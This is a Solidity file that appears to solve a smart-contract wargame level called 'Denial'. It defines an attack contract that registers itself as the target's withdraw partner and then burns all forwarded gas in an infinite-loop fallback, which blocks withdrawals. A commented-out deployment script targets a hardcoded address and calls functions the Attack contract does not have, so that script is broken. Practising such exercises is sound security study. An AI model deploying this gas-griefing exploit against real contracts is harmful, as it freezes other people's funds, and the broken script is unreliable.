// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Denial} from "z_levels/Denial.sol";
// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";


contract Attack{

    constructor(address _denialAddress) {
        Denial(payable(_denialAddress)).setWithdrawPartner(address(this));
    }

    fallback() external payable {
        while (true) {}
    }

}

// contract DenialScript is Script{


//     function run() external{

//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
//         Attack attack = new Attack(0x73379d8B82Fda494ee59555f333DF7D44483fD58);
//         attack.setWithdrawPartner(msg.sender);
//         attack.withdraw();
//         vm.stopBroadcast();
//     }
// }